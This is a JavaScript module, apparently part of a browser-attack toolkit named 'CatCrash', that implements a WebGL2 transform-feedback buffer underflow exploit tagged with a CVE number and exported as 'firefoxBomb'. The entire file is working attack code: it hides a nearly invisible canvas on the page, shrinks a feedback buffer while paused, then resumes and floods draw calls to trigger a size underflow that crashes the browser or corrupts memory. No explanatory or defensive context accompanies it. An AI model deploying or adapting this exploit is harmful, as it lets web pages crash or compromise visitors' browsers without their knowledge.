(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    // CVE-2026-74941, webgl2 transform feedback capacity underflow
    // shrink the buffer while transform feedback is paused, resume underflows size_t
    function tfCrash() {
        CC.try(function () {
            const canvas = document.createElement('canvas');
            canvas.width = 16;
            canvas.height = 16;
            canvas.style.cssText = 'position:fixed;left:0;top:0;width:1px;height:1px;opacity:0.01;pointer-events:none;';
            document.body.appendChild(canvas);

            const gl = canvas.getContext('webgl2', { antialias: false, depth: false, stencil: false });
            if (!gl) return;

            const vsrc = '#version 300 es\n' +
                'out vec4 v0; out vec4 v1; out vec4 v2; out vec4 v3;\n' +
                'void main(){ float f=float(gl_VertexID); v0=vec4(f); v1=vec4(f+1.0); v2=vec4(f+2.0); v3=vec4(f+3.0); gl_Position=vec4(0.0); gl_PointSize=1.0; }\n';
            const fsrc = '#version 300 es\nprecision highp float; out vec4 o; void main(){ o=vec4(1.0); }\n';

            const mk = function (type, src) {
                const sh = gl.createShader(type);
                gl.shaderSource(sh, src);
                gl.compileShader(sh);
                return sh;
            };

            const prog = gl.createProgram();
            gl.attachShader(prog, mk(gl.VERTEX_SHADER, vsrc));
            gl.attachShader(prog, mk(gl.FRAGMENT_SHADER, fsrc));
            gl.transformFeedbackVaryings(prog, ['v0', 'v1', 'v2', 'v3'], gl.INTERLEAVED_ATTRIBS);
            gl.linkProgram(prog);
            gl.useProgram(prog);

            const tfbuf = gl.createBuffer();
            const tfo = gl.createTransformFeedback();

            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, tfo);
            gl.bindBufferBase(gl.TRANSFORM_FEEDBACK_BUFFER, 0, tfbuf);
            gl.bufferData(gl.TRANSFORM_FEEDBACK_BUFFER, 16 * 1024 * 1024, gl.STATIC_DRAW);
            gl.enable(gl.RASTERIZER_DISCARD);
            gl.beginTransformFeedback(gl.POINTS);
            gl.drawArrays(gl.POINTS, 0, 100000);
            gl.pauseTransformFeedback();
            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, null);

            gl.bindBuffer(gl.ARRAY_BUFFER, tfbuf);
            gl.bufferData(gl.ARRAY_BUFFER, 16, gl.STATIC_DRAW);
            gl.bindBuffer(gl.ARRAY_BUFFER, null);

            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, tfo);
            gl.resumeTransformFeedback();

            for (let k = 0; k < 200; k++) {
                if (gl.isContextLost()) break;
                gl.bindBuffer(gl.ARRAY_BUFFER, null);
                gl.drawArrays(gl.POINTS, 0, 10000000);
                gl.getError();
                gl.finish();
            }

            gl.endTransformFeedback();
            gl.bindTransformFeedback(gl.TRANSFORM_FEEDBACK, null);
            gl.finish();

            CC._tf = { gl: gl, canvas: canvas, tfo: tfo, tfbuf: tfbuf, prog: prog };
        });
    }

    CC.firefoxBomb = function () {
        CC.try(tfCrash);
    };
})();
